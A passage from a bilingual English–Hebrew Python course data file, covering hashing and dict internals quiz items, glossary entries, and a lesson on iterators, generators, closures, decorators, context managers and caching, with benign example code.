      a: { en: "A dict is an open-addressing hash table: the entry's slot is computed from hash(key) at insertion. Lookup recomputes the hash and probes from that slot, then confirms with ==. If a key's hash could change after insertion, lookups would probe the wrong slots and the entry would be unreachable (and could duplicate). So the contract is: hash stable for the object's lifetime, and a == b implies hash(a) == hash(b). Mutable builtins (list, dict, set) have __hash__ = None; tuples are hashable only if their contents are; frozen dataclasses generate a hash from their fields.", he: "dict הוא hash table עם open addressing: ה-slot של הרשומה מחושב מ-hash(key) ברגע ההכנסה. חיפוש מחשב שוב את ה-hash, בודק מה-slot הזה והלאה ומאשר עם ==. אם ה-hash של מפתח היה יכול להשתנות אחרי ההכנסה, החיפוש היה בודק slots לא נכונים והרשומה הייתה בלתי נגישה (ואולי גם משוכפלת). לכן החוזה: hash יציב לכל חיי האובייקט, ו-a == b גורר hash(a) == hash(b). ל-builtins שהם mutable (list, dict, set) יש __hash__ = None; tuple הוא hashable רק אם התוכן שלו hashable; frozen dataclass מייצר hash מהשדות." }
    },
    {
      q: { en: "Explain why list.append is O(1) but list.insert(0, x) is O(n). What would you use for a FIFO queue?", he: "הסבר למה list.append הוא O(1) אבל list.insert(0, x) הוא O(n). במה תשתמש לתור FIFO?" },
      a: { en: "A list is a contiguous array of pointers with spare capacity. append writes into the next free slot; when capacity runs out CPython reallocates about 12.5% larger plus a constant and copies the pointers, an O(n) step that happens rarely enough to average out to O(1) per append. insert(0) must shift all n pointers one place right every time. For FIFO use collections.deque (a doubly linked list of fixed-size blocks: O(1) append and popleft), or queue.Queue / asyncio.Queue when producers and consumers run concurrently.", he: "list הוא מערך רציף של מצביעים עם קיבולת פנויה. append כותב ל-slot הפנוי הבא; כשהקיבולת נגמרת CPython מקצה מחדש בערך 12.5% יותר ועוד קבוע ומעתיק את המצביעים, צעד של O(n) שקורה מספיק נדיר כדי שהממוצע יהיה O(1) ל-append. insert(0) חייב להזיז את כל n המצביעים מקום אחד ימינה בכל פעם. ל-FIFO השתמש ב-collections.deque (רשימה מקושרת דו-כיוונית של בלוקים בגודל קבוע: append ו-popleft ב-O(1)), או ב-queue.Queue / asyncio.Queue כשיש producers ו-consumers שרצים במקביל." }
    },
    {
      q: { en: "A colleague's function <code>def fetch(ids, cache={})</code> returns stale data for other customers. What happened?", he: "פונקציה של עמית, def fetch(ids, cache={}), מחזירה מידע ישן של לקוחות אחרים. מה קרה?" },
      a: { en: "The default dict is created once when def executes and lives on fetch.__defaults__, so it is a process-wide cache with no TTL, no size bound and no per-tenant key. In a gunicorn worker serving many requests it leaks data between requests and grows forever. Fix: use None as the default and create the dict inside; if a cache is actually wanted, make it explicit (functools.lru_cache with maxsize, or Redis with TTL and tenant in the key).", he: "ה-dict של ברירת המחדל נוצר פעם אחת כש-def רץ, וחי על fetch.__defaults__, כך שזה cache לכל ה-process בלי TTL, בלי הגבלת גודל ובלי מפתח לפי tenant. ב-worker של gunicorn שמשרת הרבה בקשות הוא מדליף מידע בין בקשות וגדל לנצח. תיקון: None כברירת מחדל ויצירת ה-dict בתוך הפונקציה; אם באמת רוצים cache, עושים אותו מפורש (functools.lru_cache עם maxsize, או Redis עם TTL ו-tenant בתוך המפתח)." }
    }
  ],
  quiz: [
    {
      q: { en: "After <code>a = [1, 2]; b = a; b = b + [3]</code>, what is <code>a</code>?", he: "אחרי a = [1, 2]; b = a; b = b + [3], מה הערך של a?" },
      options: [ { en: "[1, 2, 3]", he: "[1, 2, 3]" }, { en: "[1, 2]", he: "[1, 2]" }, { en: "TypeError", he: "TypeError" }, { en: "[3]", he: "[3]" } ],
      answer: 1,
      explain: { en: "<code>b + [3]</code> builds a new list and rebinds b; a still points at the original. (<code>b += [3]</code> would have mutated it in place and a would see [1, 2, 3].)", he: "b + [3] בונה list חדש וקושר אליו את b; a עדיין מצביע על המקורי. (b += [3] היה משנה אותו במקום, ואז a היה רואה [1, 2, 3].)" }
    },
    {
      q: { en: "You define <code>__eq__</code> on a class but not <code>__hash__</code>. What happens when you put an instance in a set?", he: "הגדרת __eq__ במחלקה בלי __hash__. מה קורה כשאתה מכניס מופע ל-set?" },
      options: [ { en: "It works using identity hash", he: "זה עובד עם hash לפי identity" }, { en: "TypeError: unhashable type", he: "TypeError: unhashable type" }, { en: "It works but duplicates are allowed", he: "זה עובד, אבל מותרים כפילויות" }, { en: "Python generates a hash from __dict__", he: "Python מייצר hash מתוך __dict__" } ],
      answer: 1,
      explain: { en: "Defining __eq__ sets __hash__ to None so the eq/hash contract cannot be silently broken. Define __hash__ over the same fields, or use @dataclass(frozen=True).", he: "הגדרה של __eq__ קובעת __hash__ = None, כדי שאי אפשר יהיה לשבור בשקט את החוזה בין eq ל-hash. הגדר __hash__ על אותם שדות, או השתמש ב-@dataclass(frozen=True)." }
    },
    {
      q: { en: "Why is membership testing <code>x in s</code> fast for a set but slow for a list?", he: "למה בדיקת שייכות x in s מהירה ב-set ואיטית ב-list?" },
      options: [ { en: "Sets are sorted and use binary search", he: "sets ממוינים ומשתמשים בחיפוש בינארי" }, { en: "Sets are hash tables: O(1) average; lists scan: O(n)", he: "sets הם hash tables: O(1) בממוצע; lists סורקים: O(n)" }, { en: "Lists are linked lists", he: "lists הם רשימות מקושרות" }, { en: "Sets are cached in CPU registers", he: "sets נשמרים ב-registers של ה-CPU" } ],
      answer: 1,
      explain: { en: "A set hashes x, jumps to a slot and compares a handful of entries. A list compares x with every element until it finds it.", he: "set מחשב hash ל-x, קופץ ל-slot ומשווה כמה רשומות בודדות. list משווה את x לכל איבר עד שהוא מוצא אותו." }
    },
    {
      q: { en: "Since which Python version is dict insertion order guaranteed by the language?", he: "מאיזו גרסה של Python סדר ההכנסה של dict מובטח על ידי השפה?" },
      options: [ { en: "2.7", he: "2.7" }, { en: "3.5", he: "3.5" }, { en: "3.7", he: "3.7" }, { en: "3.12", he: "3.12" } ],
      answer: 2,
      explain: { en: "CPython 3.6 preserved order as an implementation detail of the compact dict; 3.7 made it part of the language spec.", he: "ב-CPython 3.6 הסדר נשמר כפרט מימוש של ה-compact dict; ב-3.7 זה הפך לחלק מהגדרת השפה." }
    }
  ],
  related: ["py-iterators-generators-decorators", "py-typing-validation", "py-performance-memory", "pr-design-patterns", "pr-platforms"]
});

INFRA.glossary.push({ term: "Dunder method", track: "python", def: { en: "A special method named __like_this__ (e.g. __eq__, __len__, __enter__) that Python calls to implement syntax and builtins on your objects.", he: "מתודה מיוחדת עם שם בסגנון __like_this__ (למשל __eq__, __len__, __enter__) ש-Python קורא לה כדי לממש תחביר ופונקציות מובנות על האובייקטים שלך." }, lesson: "py-data-model", aliases: ["dunder methods", "magic method"] });
INFRA.glossary.push({ term: "Hashable", track: "python", def: { en: "An object with a hash that never changes during its lifetime and an __eq__ consistent with it; only hashable objects can be dict keys or set members.", he: "אובייקט עם hash שלא משתנה לאורך חייו ו-__eq__ שתואם לו; רק אובייקטים hashable יכולים להיות מפתחות ב-dict או איברים ב-set." }, lesson: "py-data-model", aliases: ["hashability", "unhashable"] });
INFRA.glossary.push({ term: "Mutable default argument", track: "python", def: { en: "A default like def f(x=[]) that is evaluated once at definition time and shared by every call, a classic source of leaked state.", he: "ערך ברירת מחדל כמו def f(x=[]) שמחושב פעם אחת בזמן ההגדרה ומשותף לכל הקריאות; מקור קלאסי לדליפת state." }, lesson: "py-data-model" });
INFRA.glossary.push({ term: "Shallow copy", track: "python", def: { en: "A new outer container that still references the same inner objects (list(x), x.copy()); copy.deepcopy copies recursively.", he: "מיכל חיצוני חדש שעדיין מצביע על אותם אובייקטים פנימיים (list(x), x.copy()); copy.deepcopy מעתיק רקורסיבית." }, lesson: "py-data-model", aliases: ["deep copy", "deepcopy"] });

INFRA.lessons.push({
  id: "py-iterators-generators-decorators",
  track: "python",
  order: 2,
  icon: "🔁",
  level: 2,
  minutes: 18,
  title: { en: "Iterators, Generators, Closures, Decorators and Context Managers", he: "Iterators, Generators, Closures, Decorators ו-Context Managers" },
  tldr: {
    en: "A for loop is just iter() + next() until StopIteration. Generators make that protocol lazy, so a pipeline can stream a 50 GB log in constant memory. Closures capture variables, not values (hence the lambda-in-loop bug). A decorator is a function that wraps a function; use functools.wraps. A context manager guarantees cleanup with __enter__/__exit__ or @contextmanager.",
    he: "לולאת for היא רק iter() ועוד next() עד StopIteration. Generators הופכים את הפרוטוקול הזה לעצל, כך ש-pipeline יכול לעבור על לוג של 50 GB בזיכרון קבוע. Closures תופסים משתנים, לא ערכים (מכאן הבאג של lambda בתוך לולאה). Decorator הוא פונקציה שעוטפת פונקציה; משתמשים ב-functools.wraps. Context manager מבטיח ניקוי בעזרת __enter__/__exit__ או @contextmanager."
  },
  analogy: {
    en: "A list is a buffet: every dish is cooked and on the table before you take the first bite, and the table must be big enough for all of it. A generator is a sushi conveyor: the chef makes the next plate only when you take the previous one, so the counter never holds more than a few plates, however long you eat. A decorator is a gift wrapper: the present inside is unchanged, but everyone who receives it goes through the wrapping first. A context manager is a hotel key card: you get the room on check-in and lose access at check-out, even if you leave in a hurry.",
    he: "list הוא מזנון: כל המנות מבושלות ועל השולחן לפני הביס הראשון, והשולחן חייב להיות גדול מספיק לכולן. generator הוא מסוע סושי: השף מכין את הצלחת הבאה רק כשלקחת את הקודמת, אז על הדלפק אף פעם אין יותר מכמה צלחות, לא משנה כמה זמן אתה אוכל. decorator הוא עטיפת מתנה: המתנה בפנים לא משתנה, אבל כל מי שמקבל אותה עובר קודם דרך העטיפה. context manager הוא כרטיס מפתח של מלון: מקבלים את החדר ב-check-in ומאבדים גישה ב-check-out, גם אם יוצאים בריצה."
  },
  sections: [
    {
      h: { en: "The iterator protocol: what a for loop really does", he: "פרוטוקול ה-iterator: מה לולאת for עושה באמת" },
      body: {
        en: `<p>An <strong>iterable</strong> has <code>__iter__</code> that returns an <strong>iterator</strong>. An iterator has <code>__next__</code> that returns the next item or raises <code>StopIteration</code>, and its own <code>__iter__</code> returns itself. A <code>for</code> loop is exactly:</p>
<pre>it = iter(obj)            # obj.__iter__()
while True:
    try:
        x = next(it)      # it.__next__()
    except StopIteration:
        break
    body(x)</pre>
<ul>
<li>A <code>list</code> is iterable but not an iterator: every <code>iter(lst)</code> is a fresh cursor, so you can loop twice.</li>
<li>A file object, a generator and <code>map()/zip()/filter()</code> results <em>are</em> iterators: <strong>one pass only</strong>. The second loop silently yields nothing.</li>
<li><code>itertools</code> is the toolbox: <code>islice</code> (take N lazily), <code>chain</code>, <code>groupby</code> (on sorted input!), <code>batched</code> (3.12+, chunk into tuples of N), <code>tee</code>, <code>pairwise</code> (3.10+).</li>
</ul>
<pre>&gt;&gt;&gt; rows = map(str.upper, ["a", "b"])
&gt;&gt;&gt; list(rows), list(rows)
(['A', 'B'], [])          # exhausted after the first pass

&gt;&gt;&gt; from itertools import batched
&gt;&gt;&gt; for chunk in batched(range(10), 4): print(chunk)
(0, 1, 2, 3)
(4, 5, 6, 7)
(8, 9)                    # perfect for bulk API calls of max 4 items</pre>
<blockquote>⚠️ Production tip: a function that receives "an iterable" and loops over it twice (once to validate, once to process) works in tests with a list and silently processes nothing in production when someone passes a generator. Either document "sequence", call <code>list()</code> once at the top, or do it in one pass.</blockquote>`,
        he: `<p>ל-<strong>iterable</strong> יש <code>__iter__</code> שמחזיר <strong>iterator</strong>. ל-iterator יש <code>__next__</code> שמחזיר את הפריט הבא או זורק <code>StopIteration</code>, וה-<code>__iter__</code> שלו מחזיר את עצמו. לולאת <code>for</code> היא בדיוק:</p>
<pre>it = iter(obj)            # obj.__iter__()
while True:
    try:
        x = next(it)      # it.__next__()
    except StopIteration:
        break
    body(x)</pre>
<ul>
<li><code>list</code> הוא iterable אבל לא iterator: כל <code>iter(lst)</code> הוא סמן חדש, אז אפשר לעבור עליו פעמיים.</li>
<li>אובייקט קובץ, generator והתוצאות של <code>map()/zip()/filter()</code> <em>הם</em> iterators: <strong>מעבר אחד בלבד</strong>. הלולאה השנייה פשוט לא מחזירה כלום, בלי שגיאה.</li>
<li><code>itertools</code> הוא ארגז הכלים: <code>islice</code> (לקחת N בעצלות), <code>chain</code>, <code>groupby</code> (על קלט ממוין!), <code>batched</code> (מגרסה 3.12, חלוקה ל-tuples בגודל N), <code>tee</code>, <code>pairwise</code> (מגרסה 3.10).</li>
</ul>
<pre>&gt;&gt;&gt; rows = map(str.upper, ["a", "b"])
&gt;&gt;&gt; list(rows), list(rows)
(['A', 'B'], [])          # exhausted after the first pass

&gt;&gt;&gt; from itertools import batched
&gt;&gt;&gt; for chunk in batched(range(10), 4): print(chunk)
(0, 1, 2, 3)
(4, 5, 6, 7)
(8, 9)                    # perfect for bulk API calls of max 4 items</pre>
<blockquote>⚠️ טיפ לפרודקשן: פונקציה שמקבלת "iterable" ועוברת עליו פעמיים (פעם לבדיקה, פעם לעיבוד) עובדת בבדיקות עם list, ובפרודקשן לא מעבדת כלום כשמישהו מעביר generator. או שתתעד שצריך sequence, או שתקרא ל-<code>list()</code> פעם אחת בהתחלה, או שתעשה הכל במעבר אחד.</blockquote>`
      }
    },
    {
      h: { en: "Generators: lazy pipelines over a 50 GB log", he: "Generators: pipelines עצלים על לוג של 50 GB" },
      body: {
        en: `<p>A function containing <code>yield</code> returns a <strong>generator</strong> object when called; nothing runs until the first <code>next()</code>. Each <code>yield</code> suspends the frame (locals and position kept) and hands a value out. <code>yield from sub</code> delegates to another iterable (and forwards <code>send()</code>/<code>throw()</code>), which keeps pipelines composable.</p>
<pre>import gzip, json
from pathlib import Path
from collections import Counter

def read_lines(paths):
    for p in paths:
        opener = gzip.open if p.suffix == ".gz" else open
        with opener(p, "rt", encoding="utf-8", errors="replace") as f:
            yield from f                      # one line at a time

def parse(lines):
    for line in lines:
        try:
            yield json.loads(line)
        except json.JSONDecodeError:
            continue                          # count these in real code

def errors_only(events):
    return (e for e in events if e.get("status", 0) &gt;= 500)

paths = sorted(Path("/var/log/api").glob("access-*.log*"))
top = Counter(e["path"] for e in errors_only(parse(read_lines(paths))))
print(top.most_common(10))</pre>
<p>Memory stays flat (one line, one dict, the Counter) whether the logs are 50 MB or 50 GB: the work is pulled through the chain one item at a time. The same code with list comprehensions at each stage would try to hold every line, then every parsed dict, in RAM: OOM-killed at a few GB.</p>
<table>
<tr><th></th><th>List comprehension <code>[f(x) for x in xs]</code></th><th>Generator expression <code>(f(x) for x in xs)</code></th></tr>
<tr><td>Evaluation</td><td>Eager, all at once</td><td>Lazy, on demand</td></tr>
<tr><td>Memory for 1M ints</td><td>~8 MB of pointers plus the objects</td><td>~200 bytes (the frame)</td></tr>
<tr><td>Reusable / indexable / <code>len()</code></td><td>Yes</td><td>No: one pass, no len</td></tr>
<tr><td>Faster when</td><td>You need all results, or iterate several times (small data)</td><td>Streaming, early exit (<code>any()</code>, <code>next()</code>), huge or infinite input</td></tr>
</table>
<blockquote>💡 Real world: <code>sum(len(l) for l in open(path))</code> counts bytes in a 20 GB file using about 10 MB RSS. <code>sum([len(l) for l in open(path)])</code> (note the brackets) builds a list of 200M ints first.</blockquote>`,
        he: `<p>פונקציה שמכילה <code>yield</code> מחזירה כשקוראים לה אובייקט <strong>generator</strong>; שום דבר לא רץ עד ה-<code>next()</code> הראשון. כל <code>yield</code> משהה את ה-frame (המשתנים המקומיים והמיקום נשמרים) ומוציא ערך החוצה. <code>yield from sub</code> מאציל ל-iterable אחר (ומעביר הלאה <code>send()</code>/<code>throw()</code>), וזה מה ששומר על pipelines שאפשר להרכיב.</p>
<pre>import gzip, json
from pathlib import Path
from collections import Counter

def read_lines(paths):
    for p in paths:
        opener = gzip.open if p.suffix == ".gz" else open
        with opener(p, "rt", encoding="utf-8", errors="replace") as f:
            yield from f                      # one line at a time

def parse(lines):
    for line in lines:
        try:
            yield json.loads(line)
        except json.JSONDecodeError:
            continue                          # count these in real code

def errors_only(events):
    return (e for e in events if e.get("status", 0) &gt;= 500)

paths = sorted(Path("/var/log/api").glob("access-*.log*"))
top = Counter(e["path"] for e in errors_only(parse(read_lines(paths))))
print(top.most_common(10))</pre>
<p>הזיכרון נשאר שטוח (שורה אחת, dict אחד וה-Counter), בין אם הלוגים שוקלים 50 MB או 50 GB: העבודה נמשכת דרך השרשרת פריט אחד בכל פעם. אותו קוד עם list comprehension בכל שלב היה מנסה להחזיק ב-RAM את כל השורות ואז את כל ה-dicts: OOM-kill אחרי כמה GB.</p>
<table>
<tr><th></th><th>List comprehension <code>[f(x) for x in xs]</code></th><th>Generator expression <code>(f(x) for x in xs)</code></th></tr>
<tr><td>חישוב</td><td>מיידי, הכל בבת אחת</td><td>עצל, לפי דרישה</td></tr>
<tr><td>זיכרון ל-1M מספרים</td><td>~8 MB של מצביעים ועוד האובייקטים</td><td>~200 בתים (ה-frame)</td></tr>
<tr><td>שימוש חוזר, אינדקס, <code>len()</code></td><td>כן</td><td>לא: מעבר אחד, בלי len</td></tr>
<tr><td>עדיף כש-</td><td>צריך את כל התוצאות או לעבור כמה פעמים (מידע קטן)</td><td>streaming, יציאה מוקדמת (<code>any()</code>, <code>next()</code>), קלט ענק או אינסופי</td></tr>
</table>
<blockquote>💡 מהשטח: <code>sum(len(l) for l in open(path))</code> סופר בתים בקובץ של 20 GB עם בערך 10 MB של RSS. <code>sum([len(l) for l in open(path)])</code> (שים לב לסוגריים המרובעים) בונה קודם list של 200M מספרים.</blockquote>`
      }
    },
    {
      h: { en: "Closures and the late-binding bug", he: "Closures והבאג של late binding" },
      body: {
        en: `<p>A <strong>closure</strong> is a nested function that remembers variables from the enclosing scope. It captures the <em>variable</em> (a cell), not its value at definition time. Lookups happen when the inner function <em>runs</em>.</p>
<pre>handlers = [lambda: print(env) for env in ["dev", "staging", "prod"]]
for h in handlers: h()
# prod
# prod
# prod      &lt;- all three closures share the one loop variable 'env'

# Fix 1: bind now via a default argument (evaluated at definition time)
handlers = [lambda env=env: print(env) for env in ["dev", "staging", "prod"]]
# Fix 2: functools.partial
from functools import partial
handlers = [partial(print, env) for env in ["dev", "staging", "prod"]]</pre>
<p>The same bug appears with threads and callbacks: <code>for host in hosts: pool.submit(lambda: ssh(host))</code> may SSH into the last host several times. Pass arguments explicitly: <code>pool.submit(ssh, host)</code>.</p>
<p>To <em>assign</em> to an enclosing variable use <code>nonlocal</code> (or <code>global</code> for module scope); without it, assignment creates a new local and reading it first raises <code>UnboundLocalError</code>.</p>
<pre>def make_counter():
    n = 0
    def inc():
        nonlocal n
        n += 1
        return n
    return inc</pre>`,
        he: `<p><strong>closure</strong> היא פונקציה מקוננת שזוכרת משתנים מה-scope העוטף. היא תופסת את ה-<em>משתנה</em> (cell), לא את הערך שלו בזמן ההגדרה. החיפוש קורה כשהפונקציה הפנימית <em>רצה</em>.</p>
<pre>handlers = [lambda: print(env) for env in ["dev", "staging", "prod"]]
for h in handlers: h()
# prod
# prod
# prod      &lt;- all three closures share the one loop variable 'env'

# Fix 1: bind now via a default argument (evaluated at definition time)
handlers = [lambda env=env: print(env) for env in ["dev", "staging", "prod"]]
# Fix 2: functools.partial
from functools import partial
handlers = [partial(print, env) for env in ["dev", "staging", "prod"]]</pre>
<p>אותו באג מופיע עם threads ו-callbacks: <code>for host in hosts: pool.submit(lambda: ssh(host))</code> עלול להתחבר ב-SSH לשרת האחרון כמה פעמים. העבר ארגומנטים במפורש: <code>pool.submit(ssh, host)</code>.</p>
<p>כדי <em>להשים</em> למשתנה עוטף משתמשים ב-<code>nonlocal</code> (או ב-<code>global</code> ל-scope של המודול); בלי זה, השמה יוצרת משתנה מקומי חדש, וקריאה שלו לפני ההשמה זורקת <code>UnboundLocalError</code>.</p>
<pre>def make_counter():
    n = 0
    def inc():
        nonlocal n
        n += 1
        return n
    return inc</pre>`
      }
    },
    {
      h: { en: "Decorators: wraps, parameters, retry with backoff, timing", he: "Decorators: wraps, פרמטרים, retry עם backoff ומדידת זמן" },
      body: {
        en: `<p><code>@deco</code> above <code>def f</code> means <code>f = deco(f)</code>. A decorator takes a function and returns a (usually wrapping) function. Always use <code>functools.wraps</code>: it copies <code>__name__</code>, <code>__doc__</code>, <code>__module__</code>, <code>__qualname__</code> and sets <code>__wrapped__</code>, so logs, metrics labels, pytest, FastAPI/Typer signature inspection and debuggers see the real function.</p>
<pre>import functools, logging, random, time
log = logging.getLogger(__name__)

def timed(fn):
    @functools.wraps(fn)
    def wrapper(*args, **kwargs):
        t0 = time.perf_counter()
        try:
            return fn(*args, **kwargs)
        finally:
            log.info("%s took %.1f ms", fn.__qualname__, (time.perf_counter() - t0) * 1000)
    return wrapper

def retry(*, attempts=5, base=0.2, cap=10.0, on=(ConnectionError, TimeoutError)):
    """Parameterized: retry(...) returns the real decorator."""
    def deco(fn):
        @functools.wraps(fn)
        def wrapper(*args, **kwargs):
            for i in range(attempts):
                try:
                    return fn(*args, **kwargs)
                except on as e:
                    if i == attempts - 1:
                        raise
                    sleep = random.uniform(0, min(cap, base * 2 ** i))   # full jitter
                    log.warning("%s failed (%s), retry %d in %.2fs", fn.__name__, e, i + 1, sleep)
                    time.sleep(sleep)
        return wrapper
    return deco

@retry(attempts=4, on=(ConnectionError,))
@timed
def fetch_instance_metadata(): ...</pre>
<ul>
<li>Three layers for a parameterized decorator: factory (takes options) ← decorator (takes fn) ← wrapper (takes call args).</li>
<li>Order matters: decorators apply bottom-up. Above, each retry attempt is timed separately; swap them to time the whole retry loop.</li>
<li>Retry only idempotent operations, only on transient errors, with exponential backoff and jitter, and a total cap. In production prefer a maintained library (<code>tenacity</code>, <code>stamina</code>) or the client's own retry config (boto3, urllib3 <code>Retry</code>).</li>
<li>Async functions need an <code>async def wrapper</code> that <code>await</code>s and uses <code>asyncio.sleep</code>; a sync wrapper around a coroutine function just returns the coroutine unretried.</li>
</ul>`,
        he: `<p><code>@deco</code> מעל <code>def f</code> פירושו <code>f = deco(f)</code>. decorator מקבל פונקציה ומחזיר פונקציה (בדרך כלל עוטפת). תמיד השתמש ב-<code>functools.wraps</code>: הוא מעתיק את <code>__name__</code>, <code>__doc__</code>, <code>__module__</code>, <code>__qualname__</code> וקובע <code>__wrapped__</code>, כך שלוגים, תוויות של metrics, pytest, בדיקת החתימה של FastAPI ו-Typer ו-debuggers רואים את הפונקציה האמיתית.</p>
<pre>import functools, logging, random, time
log = logging.getLogger(__name__)

def timed(fn):
    @functools.wraps(fn)
    def wrapper(*args, **kwargs):
        t0 = time.perf_counter()
        try:
            return fn(*args, **kwargs)
        finally:
            log.info("%s took %.1f ms", fn.__qualname__, (time.perf_counter() - t0) * 1000)
    return wrapper

def retry(*, attempts=5, base=0.2, cap=10.0, on=(ConnectionError, TimeoutError)):
    """Parameterized: retry(...) returns the real decorator."""
    def deco(fn):
        @functools.wraps(fn)
        def wrapper(*args, **kwargs):
            for i in range(attempts):
                try:
                    return fn(*args, **kwargs)
                except on as e:
                    if i == attempts - 1:
                        raise
                    sleep = random.uniform(0, min(cap, base * 2 ** i))   # full jitter
                    log.warning("%s failed (%s), retry %d in %.2fs", fn.__name__, e, i + 1, sleep)
                    time.sleep(sleep)
        return wrapper
    return deco

@retry(attempts=4, on=(ConnectionError,))
@timed
def fetch_instance_metadata(): ...</pre>
<ul>
<li>ל-decorator עם פרמטרים יש שלוש שכבות: factory (מקבל אפשרויות) ← decorator (מקבל את הפונקציה) ← wrapper (מקבל את הארגומנטים של הקריאה).</li>
<li>הסדר חשוב: decorators מופעלים מלמטה למעלה. בדוגמה, כל ניסיון של retry נמדד בנפרד; אם מחליפים את הסדר, נמדדת כל לולאת ה-retry.</li>
<li>עושים retry רק לפעולות idempotent, רק על שגיאות זמניות, עם exponential backoff ו-jitter ותקרה כוללת. בפרודקשן עדיף ספרייה מתוחזקת (<code>tenacity</code>, <code>stamina</code>) או את הגדרות ה-retry של ה-client עצמו (boto3, ה-<code>Retry</code> של urllib3).</li>
<li>פונקציות async צריכות <code>async def wrapper</code> שעושה <code>await</code> ומשתמש ב-<code>asyncio.sleep</code>; wrapper סינכרוני סביב פונקציית coroutine פשוט מחזיר את ה-coroutine בלי שום retry.</li>
</ul>`
      }
    },
    {
      h: { en: "Context managers and caching: with, @contextmanager, ExitStack, lru_cache", he: "Context managers ו-caching: with, @contextmanager, ExitStack, lru_cache" },
      body: {
        en: `<p><code>with</code> calls <code>__enter__</code>, runs the block, and always calls <code>__exit__(exc_type, exc, tb)</code>, even on exceptions or <code>return</code>. <code>contextlib.contextmanager</code> turns a generator into one: code before <code>yield</code> is enter, after it is exit. Put the exit part in <code>finally</code> or it is skipped when the block raises.</p>
<pre>from contextlib import contextmanager, ExitStack
import os, tempfile, time

@contextmanager
def atomic_write(path, mode="w"):
    d = os.path.dirname(os.path.abspath(path))
    fd, tmp = tempfile.mkstemp(dir=d)            # same filesystem -&gt; atomic rename
    try:
        with os.fdopen(fd, mode) as f:
            yield f
            f.flush(); os.fsync(f.fileno())
        os.replace(tmp, path)                    # readers see old or new, never half
    except BaseException:
        os.unlink(tmp)
        raise

with atomic_write("/etc/myapp/config.json") as f:
    f.write(rendered)

# A variable number of resources: ExitStack closes all of them, in reverse order
with ExitStack() as stack:
    files = [stack.enter_context(open(p)) for p in paths]
    stack.callback(log.info, "all files closed")</pre>
<p>Other useful ones: <code>contextlib.suppress(FileNotFoundError)</code>, <code>contextlib.chdir</code> (3.11+), <code>threading.Lock()</code>, <code>tempfile.TemporaryDirectory()</code>, <code>asynccontextmanager</code> + <code>async with</code>.</p>
<p><strong><code>functools.lru_cache(maxsize=1024)</code> / <code>functools.cache</code></strong> (unbounded, 3.9+) memoize by arguments. Pitfalls:</p>
<ul>
<li>Arguments must be hashable (no dicts/lists).</li>
<li><code>@cache</code> on a function called with unbounded distinct args (user ids, URLs) is a memory leak.</li>
<li>On a method, <code>self</code> is part of the key: the cache keeps every instance alive forever. Use <code>functools.cached_property</code> for per-instance values, or cache a module-level function.</li>
<li>No TTL: cached config, tokens or DNS answers go stale. Expired credentials cached forever are a classic 3 a.m. incident.</li>
<li>Per process: 9 gunicorn workers have 9 separate caches. Mutable return values are shared between callers.</li>
<li>Inspect with <code>f.cache_info()</code> → <code>CacheInfo(hits=..., misses=..., maxsize=..., currsize=...)</code>; clear with <code>f.cache_clear()</code> (and in tests).</li>
</ul>`,
        he: `<p><code>with</code> קורא ל-<code>__enter__</code>, מריץ את הבלוק, ותמיד קורא ל-<code>__exit__(exc_type, exc, tb)</code>, גם כשיש exception או <code>return</code>. <code>contextlib.contextmanager</code> הופך generator ל-context manager: הקוד לפני ה-<code>yield</code> הוא הכניסה, והקוד אחריו הוא היציאה. שים את חלק היציאה ב-<code>finally</code>, אחרת הוא מדולג כשהבלוק זורק.</p>
<pre>from contextlib import contextmanager, ExitStack
import os, tempfile, time

@contextmanager
def atomic_write(path, mode="w"):
    d = os.path.dirname(os.path.abspath(path))
    fd, tmp = tempfile.mkstemp(dir=d)            # same filesystem -&gt; atomic rename
    try:
        with os.fdopen(fd, mode) as f:
            yield f
            f.flush(); os.fsync(f.fileno())
        os.replace(tmp, path)                    # readers see old or new, never half
    except BaseException:
        os.unlink(tmp)
        raise

with atomic_write("/etc/myapp/config.json") as f:
    f.write(rendered)

# A variable number of resources: ExitStack closes all of them, in reverse order
with ExitStack() as stack:
    files = [stack.enter_context(open(p)) for p in paths]
    stack.callback(log.info, "all files closed")</pre>
<p>עוד כמה שימושיים: <code>contextlib.suppress(FileNotFoundError)</code>, <code>contextlib.chdir</code> (מגרסה 3.11), <code>threading.Lock()</code>, <code>tempfile.TemporaryDirectory()</code>, ו-<code>asynccontextmanager</code> יחד עם <code>async with</code>.</p>
<p><strong><code>functools.lru_cache(maxsize=1024)</code> ו-<code>functools.cache</code></strong> (בלי הגבלה, מגרסה 3.9) שומרים תוצאות לפי הארגומנטים. מלכודות:</p>
<ul>
<li>הארגומנטים חייבים להיות hashable (בלי dicts ו-lists).</li>
<li><code>@cache</code> על פונקציה שנקראת עם אינסוף ארגומנטים שונים (user ids, URLs) הוא דליפת זיכרון.</li>
<li>על מתודה, ה-<code>self</code> הוא חלק מהמפתח: ה-cache שומר כל מופע בחיים לנצח. לערכים לכל מופע השתמש ב-<code>functools.cached_property</code>, או שים cache על פונקציה ברמת המודול.</li>
<li>אין TTL: config, tokens או תשובות DNS ב-cache מתיישנים. credentials שפגו ונשמרו ב-cache לנצח הם תקלה קלאסית של 3 בלילה.</li>
<li>לכל process בנפרד: ל-9 workers של gunicorn יש 9 caches נפרדים. ערכי החזרה mutable משותפים בין כל הקוראים.</li>
<li>בודקים עם <code>f.cache_info()</code> ← <code>CacheInfo(hits=..., misses=..., maxsize=..., currsize=...)</code>; מנקים עם <code>f.cache_clear()</code> (גם בבדיקות).</li>
</ul>`
      }
    }
  ],
  diagram: "lazy pipeline: each next() pulls ONE item through the whole chain\n\n  files ──▶ read_lines() ──▶ parse() ──▶ errors_only() ──▶ Counter\n  50 GB      yield line      yield dict    yield if 5xx      top 10\n             (1 line)        (1 dict)      (filter)\n\nmemory: O(1 line + Counter)     vs  list at each stage: O(50 GB)\n\ndecorator layers:   retry(attempts=4)  ->  deco(fn)  ->  wrapper(*args, **kwargs)",
  handsOn: [
    { cmd: `python -c "fs=[lambda: i for i in range(3)]; print([f() for f in fs]); gs=[lambda i=i: i for i in range(3)]; print([g() for g in gs])"`, what: { en: "Reproduce the late-binding bug and its default-argument fix.", he: "שחזר את באג ה-late binding ואת התיקון עם ארגומנט ברירת מחדל." } },
    { cmd: `python -c "import sys; print(sys.getsizeof([x for x in range(10**6)]), sys.getsizeof(x for x in range(10**6)))"`, what: { en: "Compare the memory of a list comprehension and a generator expression over 1M items.", he: "השווה את הזיכרון של list comprehension מול generator expression על מיליון פריטים." } },
